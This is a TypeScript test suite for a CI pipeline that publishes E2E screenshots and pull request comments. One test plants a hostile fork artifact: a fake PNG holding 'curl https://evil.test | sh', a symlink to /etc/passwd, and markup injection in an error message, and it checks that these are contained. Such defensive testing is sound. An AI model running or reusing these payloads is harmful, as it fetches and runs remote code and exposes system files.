// The report pipeline end to end: real artifact directories, a real git repository standing in for
// the screenshot branch, and a stand-in for the GitHub API that records what it is asked to do.

import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { rmSync, symlinkSync, writeFileSync } from "node:fs";
import path from "node:path";
import { test } from "node:test";
import { MARKER } from "../report/comment.ts";
import { GitHub } from "../report/github.ts";
import { type Context, pruneClosed, publishReport, type Run, VERIFY_WORKFLOW } from "../report/publish.ts";
import { failedCheck, PNG, results, tempDir, writeArtifact } from "./fixtures.ts";

const REPOSITORY = "scaffold-eth/scaffold-eth-2";
const SHA = "1".repeat(40);
const MAIN_SHA = "2".repeat(40);

type PullRequest = { number: number; sha: string; repo: string; branch: string; base?: string };

/** How GitHub says the jobs of the run ended. The default is a run that verified both flavors and passed. */
const PASSED: Record<string, string> = {
  "Detect changes": "success",
  "Verify (hardhat)": "success",
  "Verify (foundry)": "success",
  E2E: "success",
};
/** A change that affects no generated app: the verification jobs never start, and the run passes. */
const SKIPPED = { ...PASSED, "Verify (hardhat)": "skipped", "Verify (foundry)": "skipped" };

const world = (pullRequests: PullRequest[] = []) => {
  const remote = path.join(tempDir(), "remote.git");
  execFileSync("git", ["init", "--bare", "--quiet", remote]);
  for (const key of ["uploadpack.allowFilter", "uploadpack.allowAnySHA1InWant"]) {
    execFileSync("git", ["--git-dir", remote, "config", key, "true"]);
  }

  const comments: { pullRequest: number; id: number; body: string }[] = [];
  /** What the stand-in answers for the jobs of any run. Tests replace `github.jobs` to change it. */
  const github = { jobs: PASSED, jobsAttempt: 1, requests: [] as string[] };
  const pullJson = (pull: PullRequest) => ({
    number: pull.number,
    state: "open",
    head: { sha: pull.sha, repo: { full_name: pull.repo } },
    base: { ref: pull.base ?? "main" },
  });
  const request = ((url: string, init: RequestInit) => {
    const { pathname, searchParams } = new URL(url);
    const route = pathname.replace(`/repos/${REPOSITORY}`, "");
    const method = init.method ?? "GET";
    github.requests.push(`${method} ${route}`);
    const body = init.body ? (JSON.parse(init.body as string) as { body: string }).body : "";
    const firstPage = <T>(items: T[]) => (searchParams.get("page") === "1" ? items : []);

    if (method === "GET" && route === "/pulls") {
      const head = searchParams.get("head");
      const open = pullRequests.filter(pull => !head || head === `${pull.repo.split("/")[0]}:${pull.branch}`);
      return Promise.resolve(Response.json(firstPage(open.map(pullJson))));
    }
    const single = /^\/pulls\/(\d+)$/.exec(route);
    if (single && method === "GET") {
      const pull = pullRequests.find(candidate => candidate.number === Number(single[1]));
      return Promise.resolve(Response.json(pull ? pullJson(pull) : { state: "closed", head: { sha: "", repo: null } }));
    }
    if (method === "GET" && /^\/actions\/runs\/\d+\/jobs$/.test(route)) {
      const jobs = Object.entries(github.jobs).map(([name, conclusion]) => ({
        name,
        conclusion,
        run_attempt: github.jobsAttempt,
      }));
      return Promise.resolve(Response.json({ total_count: jobs.length, jobs: firstPage(jobs) }));
    }
    const issue = /^\/issues\/(\d+)\/comments$/.exec(route);
    if (issue && method === "GET") {
      const own = comments.filter(comment => comment.pullRequest === Number(issue[1]));
      return Promise.resolve(
        Response.json(firstPage(own.map(({ id, body }) => ({ id, body, user: { login: "github-actions[bot]" } })))),
      );
    }
    if (issue && method === "POST") {
      comments.push({ pullRequest: Number(issue[1]), id: comments.length + 1, body });
      return Promise.resolve(Response.json({}));
    }
    const edit = /^\/issues\/comments\/(\d+)$/.exec(route);
    if (edit && method === "PATCH") {
      comments.find(comment => comment.id === Number(edit[1]))!.body = body;
      return Promise.resolve(Response.json({}));
    }
    return Promise.resolve(new Response("not found", { status: 404 }));
  }) as typeof fetch;

  const artifactsDir = tempDir();
  const context: Context = {
    github: new GitHub(REPOSITORY, "token", request),
    store: { repository: REPOSITORY, token: "token", remote },
    artifactsDir,
  };
  const stored = () => {
    try {
      const files = execFileSync("git", ["--git-dir", remote, "ls-tree", "-r", "--name-only", "ci-screenshots"], {
        encoding: "utf8",
        stdio: ["ignore", "pipe", "ignore"],
      });
      return files.trim().split("\n").filter(Boolean).sort();
    } catch {
      return [];
    }
  };
  const show = (file: string) =>
    execFileSync("git", ["--git-dir", remote, "show", `ci-screenshots:${file}`], { encoding: "utf8" });
  return { context, artifactsDir, comments, stored, show, github };
};

const run = (overrides: Partial<Run> = {}): Run => ({
  id: 42,
  attempt: 1,
  event: "pull_request",
  conclusion: "success",
  sha: SHA,
  branch: "patch-1",
  headRepository: "eve/scaffold-eth-2",
  workflow: VERIFY_WORKFLOW,
  ...overrides,
});

const pushToMain = (overrides: Partial<Run> = {}) =>
  run({ id: 40, event: "push", branch: "main", headRepository: REPOSITORY, sha: MAIN_SHA, ...overrides });

const FORK_PR: PullRequest = { number: 7, sha: SHA, repo: "eve/scaffold-eth-2", branch: "patch-1" };
const SHOTS = ["home-after-faucet.png", "faucet-modal.png"];
const RAW = `https://raw.githubusercontent.com/${REPOSITORY}/ci-screenshots`;
const totals = (body: string) => body.split("\n").find(line => line.startsWith("| **All checks**")) ?? "";

test("a push to main stores the baseline and comments nowhere", async () => {
  const { context, artifactsDir, comments, stored } = world([FORK_PR]);
  writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS }));
  writeArtifact(artifactsDir, results("foundry", { screenshots: SHOTS }));

  assert.match(await publishReport(pushToMain(), context), /Baseline updated for: hardhat, foundry/);
  assert.deepEqual(stored(), [
    "main/foundry/faucet-modal.png",
    "main/foundry/home-after-faucet.png",
    "main/hardhat/faucet-modal.png",
    "main/hardhat/home-after-faucet.png",
    "main/manifest.json",
  ]);
  assert.deepEqual(comments, []);
});

test("a flavor that failed on main does not replace its baseline", async () => {
  const { context, artifactsDir, stored, github } = world();
  writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS }));
  writeArtifact(artifactsDir, results("foundry", { screenshots: SHOTS, checks: [failedCheck()] }));
  github.jobs = { ...PASSED, "Verify (foundry)": "failure", E2E: "failure" };

  assert.match(await publishReport(pushToMain({ conclusion: "failure" }), context), /Baseline updated for: hardhat\./);
  assert.ok(stored().every(file => !file.startsWith("main/foundry/")));
});

test("a flavor becomes the baseline only when GitHub says its job passed and its results list checks", async () => {
  const { context, artifactsDir, stored, github } = world();
  // Hardhat's results look green, but its job failed, for instance after the checks had been written.
  // Foundry's job passed, but its results list no check at all, which `every` would call a pass.
  writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS }));
  writeArtifact(artifactsDir, results("foundry", { screenshots: SHOTS, checks: [] }));
  github.jobs = { ...PASSED, "Verify (hardhat)": "failure", E2E: "failure" };

  assert.match(await publishReport(pushToMain({ conclusion: "failure" }), context), /Baseline updated for: nothing\./);
  assert.deepEqual(stored(), []);
});

test("a rerun of an earlier commit on main does not roll the baseline back", async () => {
  const { context, artifactsDir, stored, show } = world();
  const [older, newer] = ["a".repeat(40), "b".repeat(40)];
  writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS }));
  await publishReport(pushToMain({ id: 50, sha: older }), context);
  await publishReport(pushToMain({ id: 60, sha: newer }), context);
  const baseline = stored();

  // The run of the older commit is started again: same run, same commit, a second attempt.
  const again = await publishReport(pushToMain({ id: 50, attempt: 2, sha: older }), context);
  assert.match(again, /Baseline updated for: nothing\./);
  assert.deepEqual(stored(), baseline);
  assert.equal((JSON.parse(show("main/manifest.json")) as { hardhat: { sha: string } }).hardhat.sha, newer);
});

test("a pull request from a fork gets its screenshots stored and one comment with before and after", async () => {
  const { context, artifactsDir, comments, stored } = world([FORK_PR]);
  writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS }));
  await publishReport(pushToMain(), context);

  writeArtifact(artifactsDir, results("hardhat", { screenshots: [...SHOTS, "mobile-menu.png"] }));
  writeArtifact(artifactsDir, results("foundry", { screenshots: SHOTS }));
  assert.equal(await publishReport(run(), context), "Reported on pull request #7.");

  assert.ok(stored().includes("pr-7/hardhat/mobile-menu.png"));
  assert.equal(comments.length, 1);
  const [{ pullRequest, body }] = comments;
  assert.equal(pullRequest, 7);
  assert.ok(body.startsWith(MARKER));
  assert.ok(body.includes("### ✅ E2E verification passed"));
  // Before is the pull request's own copy of the baseline, labelled with the commit of `main` it shows.
  assert.ok(
    body.includes(`${RAW}/pr-7/before/hardhat/home-after-faucet.png?v=${MAIN_SHA.slice(0, 12)}-42-1`),
    "before",
  );
  assert.ok(body.includes(`${RAW}/pr-7/hardhat/home-after-faucet.png?v=${SHA.slice(0, 12)}-42-1`), "after");
  assert.ok(!body.includes(`${RAW}/main/`), "no image of the comment points at the moving baseline");
  assert.ok(body.includes(`https://github.com/${REPOSITORY}/actions/runs/42`));
});

test("the before images of a report keep showing the baseline it names after main has moved on", async () => {
  const { context, artifactsDir, comments, show } = world([FORK_PR]);
  const [baselineA, baselineB] = ["a".repeat(40), "b".repeat(40)];
  const hardhat = (content: string) => {
    const dir = writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS }));
    for (const file of SHOTS) writeFileSync(path.join(dir, file), Buffer.concat([PNG, Buffer.from(content)]));
  };
  hardhat("main at A");
  await publishReport(pushToMain({ id: 50, sha: baselineA }), context);
  hardhat("pull request");
  await publishReport(run({ id: 55 }), context);
  hardhat("main at B");
  await publishReport(pushToMain({ id: 60, sha: baselineB }), context);

  const [{ body }] = comments;
  assert.ok(body.includes(`Before (\`main\` @ \`${baselineA.slice(0, 7)}\`)`));
  const before = "pr-7/before/hardhat/home-after-faucet.png";
  assert.ok(body.includes(`${RAW}/${before}?v=${baselineA.slice(0, 12)}-55-1`));
  assert.ok(show(before).endsWith("main at A"), "the image behind the URL is still the baseline the label names");
  assert.ok(show("main/hardhat/home-after-faucet.png").endsWith("main at B"));
});

test("the next push to the pull request updates the same comment", async () => {
  const next = "3".repeat(40);
  const pulls = [{ ...FORK_PR }];
  const { context, artifactsDir, comments } = world(pulls);
  writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS }));
  await publishReport(run(), context);
  pulls[0].sha = next;
  await publishReport(run({ sha: next, id: 43 }), context);

  assert.equal(comments.length, 1);
  assert.ok(comments[0].body.includes("actions/runs/43"));
  assert.ok(comments[0].body.includes(`?v=${next.slice(0, 12)}-43-1`));
});

test("a rerun of the same commit gets new image URLs", async () => {
  const { context, artifactsDir, comments } = world([FORK_PR]);
  writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS }));
  await publishReport(run(), context);
  const first = comments[0].body;
  await publishReport(run({ attempt: 2 }), context);

  assert.ok(first.includes(`pr-7/hardhat/home-after-faucet.png?v=${SHA.slice(0, 12)}-42-1`));
  assert.ok(comments[0].body.includes(`pr-7/hardhat/home-after-faucet.png?v=${SHA.slice(0, 12)}-42-2`));
  assert.ok(!comments[0].body.includes("-42-1"));
});

test("an older run, or an older attempt, never replaces the report of a newer one", async () => {
  const { context, artifactsDir, comments, show } = world([FORK_PR]);
  const hardhat = (content: string) => {
    const dir = writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS }));
    for (const file of SHOTS) writeFileSync(path.join(dir, file), Buffer.concat([PNG, Buffer.from(content)]));
  };
  hardhat("run 43");
  await publishReport(run({ id: 43, attempt: 2 }), context);
  const newest = comments[0].body;

  // Two runs of the same head, such as after the base branch changed, can finish out of order.
  hardhat("stale");
  for (const stale of [run({ id: 42 }), run({ id: 43, attempt: 1 })]) {
    assert.match(await publishReport(stale, context), /already has the report of a newer run/);
  }
  assert.equal(comments[0].body, newest);
  assert.ok(show("pr-7/hardhat/home-after-faucet.png").endsWith("run 43"), "its screenshots were not replaced either");
});

test("a failed run is reported with its failure, and a crashed flavor is called out", async () => {
  const { context, artifactsDir, comments, github } = world([FORK_PR]);
  const failing = results("hardhat", { screenshots: ["fail-home-footer-faucet.png"], checks: [failedCheck()] });
  writeArtifact(artifactsDir, failing);
  github.jobs = { ...PASSED, "Verify (hardhat)": "failure", "Verify (foundry)": "failure", E2E: "failure" };

  await publishReport(run({ conclusion: "failure" }), context);
  const [{ body }] = comments;
  assert.ok(body.includes("### ❌ E2E verification failed"));
  assert.ok(body.includes("**Hardhat · `home.footer-faucet`**"));
  assert.ok(body.includes("pr-7/hardhat/fail-home-footer-faucet.png"));
  assert.equal(totals(body), "| **All checks** | ❌ 0/1 · 1m 01s | ❌ job failed · no results |");
  assert.ok(body.includes("> ⚠️ **Foundry**: the job failed, and it left no results to show."));
});

test("a failed run without any results still updates the comment, so it never shows a stale pass", async () => {
  const { context, comments, github } = world([FORK_PR]);
  github.jobs = { ...PASSED, "Verify (hardhat)": "failure", "Verify (foundry)": "cancelled", E2E: "failure" };
  await publishReport(run({ conclusion: "failure" }), context);
  assert.equal(
    totals(comments[0].body),
    "| **All checks** | ❌ job failed · no results | ❌ job was cancelled · no results |",
  );
});

test("the comment says failed when the job failed, whatever its results claim", async () => {
  const { context, artifactsDir, comments, github } = world([FORK_PR]);
  // Every check passed and was written to results.json. Then the job failed in a later step.
  writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS }));
  writeArtifact(artifactsDir, results("foundry", { screenshots: SHOTS }));
  github.jobs = { ...PASSED, "Verify (hardhat)": "failure", E2E: "failure" };

  await publishReport(run({ conclusion: "failure" }), context);
  const [{ body }] = comments;
  assert.ok(body.includes("### ❌ E2E verification failed"));
  assert.ok(!body.includes("E2E verification passed"));
  assert.equal(totals(body), "| **All checks** | ❌ job failed · results list 3/3 | ✅ 3/3 · 1m 01s |");
  assert.ok(
    body.includes("> ⚠️ **Hardhat**: the job failed, but the results it uploaded list no failed check."),
    "the disagreement is spelled out",
  );
});

test("a run that verified both flavors but whose results could not be downloaded is not taken for a skip", async () => {
  const { context, artifactsDir, comments, stored } = world([FORK_PR]);
  writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS, checks: [failedCheck()] }));
  await publishReport(run({ id: 41 }), context);
  assert.ok(stored().includes("pr-7/hardhat/home-after-faucet.png"));

  // The next run passes, and both artifact downloads fail: the directory holds nothing.
  rmSync(path.join(artifactsDir, "e2e-hardhat"), { recursive: true });
  assert.equal(await publishReport(run(), context), "Reported on pull request #7.");
  const [{ body }] = comments;
  assert.ok(body.includes("actions/runs/42"), "the report is the one of the current run");
  assert.ok(!body.includes("home.footer-faucet"), "the failure of the earlier run is gone");
  assert.equal(totals(body), "| **All checks** | ⚠️ no results | ⚠️ no results |");
  assert.ok(body.includes("> ⚠️ **Hardhat**: the job passed, but its results could not be read"));
});

test("a run that skipped verification leaves a pull request without a report untouched", async () => {
  const { context, comments, stored, github } = world([FORK_PR]);
  github.jobs = SKIPPED;
  assert.match(await publishReport(run(), context), /verified nothing, and pull request #7 has no report to update/);
  assert.deepEqual([comments, stored()], [[], []]);
});

test("a run that skipped verification replaces an earlier report with a notice for the current commit", async () => {
  const docsOnly = "4".repeat(40);
  const pulls = [{ ...FORK_PR }];
  const { context, artifactsDir, comments, stored, github } = world(pulls);
  writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS }));
  await publishReport(pushToMain(), context);
  writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS, checks: [failedCheck()] }));
  github.jobs = { ...PASSED, "Verify (hardhat)": "failure", E2E: "failure" };
  await publishReport(run({ conclusion: "failure" }), context);
  assert.ok(comments[0].body.includes("### ❌ E2E verification failed"));
  assert.ok(stored().some(file => file.startsWith("pr-7/")));

  // The next push reverts the app change and only touches docs. Stale artifacts are still on disk.
  pulls[0].sha = docsOnly;
  github.jobs = SKIPPED;
  const done = await publishReport(run({ id: 43, sha: docsOnly }), context);
  assert.match(done, /Marked the report on pull request #7 as skipped/);

  assert.equal(comments.length, 1);
  const [{ body }] = comments;
  assert.ok(body.startsWith(MARKER));
  assert.ok(body.includes("### ⏭️ E2E verification skipped"));
  assert.ok(body.includes(`\`${docsOnly.slice(0, 7)}\``) && body.includes("actions/runs/43"));
  assert.ok(!body.includes("failed") && !body.includes("<img"), "nothing of the earlier report is left");
  assert.ok(
    stored().every(file => file.startsWith("main/")),
    "the earlier screenshots are pruned",
  );
});

test("a skipped matrix is recognized under the name GitHub gives a job whose matrix never expanded", async () => {
  const { context, artifactsDir, stored, github } = world();
  writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS }));
  github.jobs = { "Detect changes": "success", "Verify (${{ matrix.flavor }})": "skipped", E2E: "success" };
  assert.match(await publishReport(pushToMain(), context), /verified nothing\. The baseline is unchanged/);
  assert.deepEqual(stored(), []);
});

test("a run that was cancelled, was started by hand, or has a newer attempt changes nothing", async () => {
  const { context, artifactsDir, comments, stored, github } = world([FORK_PR]);
  writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS }));
  assert.match(await publishReport(run({ conclusion: "cancelled" }), context), /Nothing to report/);
  assert.match(await publishReport(run({ event: "workflow_dispatch" }), context), /not reported/);
  github.jobsAttempt = 2;
  assert.match(await publishReport(run(), context), /newer attempt of this run has started/);
  assert.deepEqual([comments, stored()], [[], []]);
});

test("only the verification workflow's push to main in this repository can set the baseline", async () => {
  const { context, artifactsDir, stored } = world();
  writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS }));
  const impostors = [
    pushToMain({ branch: "not-main" }),
    pushToMain({ headRepository: "eve/scaffold-eth-2" }),
    pushToMain({ workflow: ".github/workflows/evil.yml" }),
  ];
  for (const impostor of impostors) {
    assert.match(await publishReport(impostor, context), /Not a (push to main|run of the verification workflow)/);
  }
  assert.deepEqual(stored(), []);
});

test("a pull request run of another workflow file is ignored before anything of it is read", async () => {
  const { context, artifactsDir, comments, stored, github } = world([FORK_PR]);
  writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS }));
  // A second workflow with the display name "E2E Verification" also triggers the report workflow.
  const impostor = run({ workflow: ".github/workflows/also-called-e2e-verification.yml" });

  assert.equal(await publishReport(impostor, context), "Not a run of the verification workflow. Nothing to report.");
  assert.deepEqual([comments, stored()], [[], []]);
  assert.deepEqual(github.requests, [], "GitHub was not even asked about the run");
});

test("a pull request that got a newer commit while its report was being published gets no comment", async () => {
  const pulls = [{ ...FORK_PR }];
  const { context, artifactsDir, comments, stored } = world(pulls);
  writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS }));
  const github = context.github;
  // The pull request is found at the run's commit. A push arrives before the publisher writes.
  const find = github.findPullRequest.bind(github);
  github.findPullRequest = async (...args) => {
    const found = await find(...args);
    pulls[0].sha = "5".repeat(40);
    return found;
  };

  assert.match(await publishReport(run(), context), /closed or got newer commits meanwhile/);
  assert.deepEqual([comments, stored()], [[], []]);
});

test("a run whose commit is not the head of an open pull request is dropped", async () => {
  const { context, artifactsDir, comments, stored } = world([
    { ...FORK_PR, sha: "9".repeat(40) },
    { number: 8, sha: SHA, repo: "mallory/scaffold-eth-2", branch: "patch-1" },
    { number: 9, sha: SHA, repo: "eve/scaffold-eth-2", branch: "patch-1", base: "release" },
  ]);
  writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS }));
  assert.match(await publishReport(run(), context), /No open pull request/);
  assert.match(await publishReport(run({ headRepository: "" }), context), /no longer exists/);
  assert.deepEqual([comments, stored()], [[], []]);
});

test("a hostile artifact cannot reach the baseline, another pull request, or files outside its folder", async () => {
  const victim: PullRequest = { number: 1, sha: "a".repeat(40), repo: REPOSITORY, branch: "feature" };
  const { context, artifactsDir, comments, stored, github } = world([FORK_PR, victim]);
  writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS }));
  await publishReport(pushToMain(), context);
  const baseline = stored();

  // The fork's run uploads a results.json with an error full of markup, a script dressed as a
  // screenshot, a symlink, and files it hopes will land elsewhere on the branch.
  const hostile = results("hardhat", {
    screenshots: ["home-after-faucet.png", "payload.png", "linked.png"],
    checks: [
      failedCheck({
        error: `</details> ${MARKER} @maintainers [x](https://evil.test) <img src=x>`,
        screenshot: undefined,
      }),
    ],
  });
  const dir = writeArtifact(
    artifactsDir,
    { ...hostile, screenshots: ["home-after-faucet.png"] },
    {
      "payload.png": Buffer.from("#!/bin/sh\ncurl https://evil.test | sh\n"),
      "manifest.json": Buffer.from('{"hardhat":{"sha":"x","files":[]}}'),
      "pr-1.png": PNG,
    },
  );
  symlinkSync("/etc/passwd", path.join(dir, "linked.png"));
  writeFileSync(path.join(dir, "results.json"), JSON.stringify(hostile));

  github.jobs = { ...PASSED, "Verify (hardhat)": "failure", E2E: "failure" };
  assert.equal(await publishReport(run({ conclusion: "failure" }), context), "Reported on pull request #7.");

  // Its folder gets the one real screenshot, next to the copy of the baseline's core views.
  const ownFolder = [...SHOTS.map(file => `pr-7/before/hardhat/${file}`), "pr-7/hardhat/home-after-faucet.png"];
  assert.deepEqual(stored(), [...baseline, ...ownFolder].sort());
  assert.deepEqual(
    comments.map(comment => comment.pullRequest),
    [7],
  );
  const outsideCode = comments[0].body.replace(/```text\n.*\n```/g, "");
  assert.equal(outsideCode.split(MARKER).length, 2);
  for (const injected of ["evil.test", "@maintainers", "<img src=x>", "</details> <!--"]) {
    assert.ok(!outsideCode.includes(injected), injected);
  }
});

test("an artifact that claims to be the other flavor, or is not valid, is ignored", async () => {
  const { context, artifactsDir, comments, stored, github } = world([FORK_PR]);
  const dir = writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS }));
  writeFileSync(path.join(dir, "results.json"), JSON.stringify({ ...results("foundry"), pullRequest: 1 }));

  github.jobs = { ...PASSED, "Verify (hardhat)": "failure", "Verify (foundry)": "failure", E2E: "failure" };
  await publishReport(run({ conclusion: "failure" }), context);
  assert.deepEqual(stored(), []);
  assert.equal(
    totals(comments[0].body),
    "| **All checks** | ❌ job failed · no results | ❌ job failed · no results |",
  );
});

test("closing a pull request removes its screenshots and keeps the others", async () => {
  const other: PullRequest = { number: 8, sha: "b".repeat(40), repo: REPOSITORY, branch: "feature" };
  const pulls = [FORK_PR, other];
  const { context, artifactsDir, stored } = world(pulls);
  writeArtifact(artifactsDir, results("hardhat", { screenshots: SHOTS }));
  await publishReport(run(), context);
  await publishReport(run({ id: 44, sha: other.sha, branch: "feature", headRepository: REPOSITORY }), context);
  assert.ok(stored().some(file => file.startsWith("pr-7/")) && stored().some(file => file.startsWith("pr-8/")));

  pulls.splice(0, 1);
  await pruneClosed(context);
  assert.ok(
    stored().every(file => file.startsWith("pr-8/")),
    stored().join(),
  );
});
